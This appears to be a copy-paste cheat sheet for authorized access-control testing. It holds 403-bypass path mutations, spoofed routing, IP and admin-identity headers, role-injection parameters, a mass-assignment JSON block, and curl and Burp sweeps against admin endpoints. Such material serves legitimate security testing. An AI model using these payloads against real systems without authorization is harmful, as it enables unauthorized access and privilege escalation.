# Payloads & Cheat-Sheet

Copy-paste library for access-control testing: the 403-bypass path/header set, routing &
identity headers, role/privilege param and field names, forced-browse wordlist pointers, and
ready `curl`/Burp snippets. Replace `‹…›` placeholders and keep it inside the authorized scope
and on your own test accounts. Legend: `‹…›` placeholder · `★` high-signal · `⚑` gotcha.

---

## 1. 403/401-bypass path mutations ★

Run every one of these against a `403`/`401` path (`/admin` shown). Send with
`curl --path-as-is` so your client doesn't normalize the trick away.
```
/admin
/admin/                 /admin/.                /admin/./               /admin//
//admin                 ///admin                /./admin                /admin%2f
/%2e/admin              /admin/%2e               /%2eadmin               %2fadmin
/%252e/admin            /admin%252f              /%25%32%65/admin
/admin..;/              /..;/admin               /admin;/                /.;/admin
/;/admin                /admin;foo=bar           /admin/;/
/admin.json             /admin.html              /admin.x                /admin;.css
/ADMIN                  /Admin                   /aDmIn                  /ADMIN/
/allowed/../admin       /static/..%2fadmin       /js/%2e%2e/admin
/%ef%bc%8fadmin         /admin%c0%af             /admin%e2%80%8b          /%uff0fadmin
/admin%09               /admin%20                /admin%0d                /admin%0a
/admin%0c               /admin%00                /admin#                  /admin?
/admin%23               /admin\                  /admin%5c                /admin/..%5c
/admin/web.config::$DATA
/public/..;/admin       /public/..;/manager/html
```

## 2. Routing / URL-override headers ★

Point the request line at a public path, the header at the privileged one.
```
X-Original-URL: /admin/deleteUser
X-Rewrite-URL: /admin/deleteUser
X-Override-URL: /admin
X-Forwarded-Path: /admin
X-Rewrite-Path: /admin
X-Original-Path: /admin
```

## 3. Source-IP / internal-only headers ★

Set each to `127.0.0.1` (also try `10.0.0.1`, `192.168.0.1`, `172.16.0.1`, and
`127.0.0.1, ‹realproxy›`).
```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Remote-Addr: 127.0.0.1
X-Client-IP: 127.0.0.1
True-Client-IP: 127.0.0.1
Client-IP: 127.0.0.1
X-ProxyUser-Ip: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
X-Forwarded: for=127.0.0.1
Forwarded: for=127.0.0.1
Forwarded-For: 127.0.0.1
X-Custom-IP-Authorization: 127.0.0.1
```

## 4. Host / Referer / Origin gates
```
Host: localhost
X-Forwarded-Host: localhost
X-Forwarded-Server: localhost
Referer: https://‹t›/admin
Origin: https://‹t›
X-Internal: true
X-From-Gateway: true
X-Requested-With: XMLHttpRequest
```

## 5. Identity / role / tenant headers ★
```
X-User-Id: ‹admin-id›
X-User: admin@‹t›
X-Username: admin
X-Account-Id: ‹admin-id›
X-Customer-Id: ‹admin-id›
X-Role: admin
X-Roles: admin
X-Is-Admin: true
X-Admin: true
X-Forwarded-User: admin
X-Forwarded-Groups: admin
X-Auth-Request-User: admin
X-Auth-Request-Groups: admin
X-Remote-User: admin
X-Authenticated-User: admin
X-WEBAUTH-USER: admin
# tenant / org (cross-tenant):
X-Tenant-Id: ‹otherOrg›
X-Org-Id: 2
X-Organization: ‹other›
X-Workspace-Id: ‹other›
X-Company-Id: ‹other›
# method override:
X-HTTP-Method-Override: DELETE
X-Method-Override: PUT
X-HTTP-Method: DELETE
```

## 6. Role / privilege parameter & field names ★

Try as query params, form fields, JSON keys, and cookie names.
```
role  roles  is_admin  isAdmin  admin  is_staff  isStaff  superuser  super  staff
privilege  privileges  perm  perms  permission  permissions  access_level  accessLevel
user_level  userLevel  level  rank  grade  scope  scopes  group  groupId  group_id
account_type  accountType  usertype  userType  type  plan  tier  subscription
verified  is_verified  emailVerified  approved  is_approved  active  status  enabled
debug  test  preview  internal  edit  readonly  impersonate  act_as  on_behalf_of
owner  ownerId  owner_id  user_id  userId  uid  org_id  orgId  tenant_id  tenantId
company_id  workspace_id  price  amount  balance  credits  discount
```
Common privileged **values**: `true` `1` `admin` `administrator` `root` `owner` `superadmin`
`staff` `enterprise` `premium` `0` (for price) · as types: `"true"` `[ "admin" ]`
`{"name":"admin"}` `[]`.

## 7. Mass-assignment JSON block ★
```json
{
  "role":"admin","roles":["admin"],"isAdmin":true,"is_admin":true,"is_staff":true,
  "superuser":true,"admin":true,"permissions":["*"],"scopes":["admin:all"],
  "groupId":1,"group":"admins","team":"owners","account_type":"staff",
  "verified":true,"emailVerified":true,"approved":true,"status":"active","active":true,
  "plan":"enterprise","tier":"premium","balance":999999,"price":0,"credits":99999,
  "ownerId":"‹me›","user_id":"‹me›","org_id":"‹target›","tenant_id":"‹target›"
}
```

## 8. Forced-browse / admin-panel wordlist pointers

- **SecLists** — `Discovery/Web-Content/`: `raft-*-words.txt`, `raft-*-files.txt`,
  `common.txt`, `AdminPanels.txt`, `CMS/*`, `api/api-endpoints.txt`,
  `swagger.txt`, `spring-boot.txt`, `quickhits.txt`.
- **Assetnote / commonspeak2** wordlists for large-scope API route discovery.
- **Hand-seeded admin list:**
  `admin admin/ administrator manage management dashboard console panel backend cms
   admin/users admin/users/all admin/deleteUser admin/createUser admin/impersonate
   api/admin api/admin/users users/export_all internal debug metrics
   actuator actuator/env actuator/heapdump actuator/jolokia swagger-ui v3/api-docs
   .git/HEAD .env .svn/entries phpinfo.php server-status h2-console graphiql`.

## 9. curl snippets

**Verb sweep on a 403 path:**
```bash
for m in GET POST PUT PATCH DELETE HEAD OPTIONS TRACE FOO; do
  printf '%s ' "$m"; curl -s -o /dev/null -w '%{http_code}\n' -X "$m" \
    --path-as-is -H "Cookie: session=‹LOW›" "https://‹t›/admin/deleteUser?username=‹you›"
done
```
**Path-mutation sweep (uses list from §1):**
```bash
while read p; do
  printf '%s -> ' "$p"; curl -s -o /dev/null -w '%{http_code}\n' \
    --path-as-is -H "Cookie: session=‹LOW›" "https://‹t›$p"
done < paths.txt
```
**Header-override sweep:**
```bash
for h in "X-Original-URL: /admin" "X-Rewrite-URL: /admin" \
         "X-Forwarded-For: 127.0.0.1" "X-Custom-IP-Authorization: 127.0.0.1" \
         "X-Remote-User: admin" "X-Role: admin"; do
  printf '%s -> ' "$h"; curl -s -o /dev/null -w '%{http_code}\n' \
    -H "$h" -H "Cookie: session=‹LOW›" "https://‹t›/"
done
```
**Mass-assignment probe (then re-read to confirm):**
```bash
curl -s -X PATCH "https://‹t›/api/me" -H "Cookie: session=‹LOW›" \
  -H 'Content-Type: application/json' --data-raw '{"role":"admin"}'
curl -s "https://‹t›/api/me" -H "Cookie: session=‹LOW›"   # did role stick?
```
**Spring Actuator quick check:**
```bash
for e in env heapdump jolokia gateway/routes mappings configprops beans threaddump; do
  printf '%s -> ' "$e"; curl -s -o /dev/null -w '%{http_code}\n' "https://‹t›/actuator/$e"
done
```
**GraphQL field-authz / schema probe:**
```bash
curl -s "https://‹t›/graphql" -H 'Content-Type: application/json' \
  --data-raw '{"query":"query{me{id email role apiKey auditLog}}"}'
```

## 10. Burp quick-config (role matrix)

- **Autorize** — set the low-priv cookie/header as the "enforcement" token; browse as high-priv;
  every request is replayed low-priv and flagged `Bypassed!` where authz is missing (`09`).
- **Auth Analyzer / AuthMatrix** — define identities (anon / userA / userB / admin) and replay
  each request as each; green where an identity reached what it shouldn't.
- **Match & Replace** — inject a bypass header on every request (e.g. add `X-Original-URL`),
  or strip/swap the session token.
- **Intruder / Turbo Intruder** — verb and path-mutation sweeps across a target path list.

> ⚑ Every automated hit (403-bypass tool, Intruder, Autorize) still needs a manual confirm
> that the privileged **action/data actually occurred** — a decoy 200 "access denied" body
> (`03` §A4) and an echo of your *own* object both fool a status-code check. Throttle sweeps,
> respect program rate limits, and keep all activity in scope.
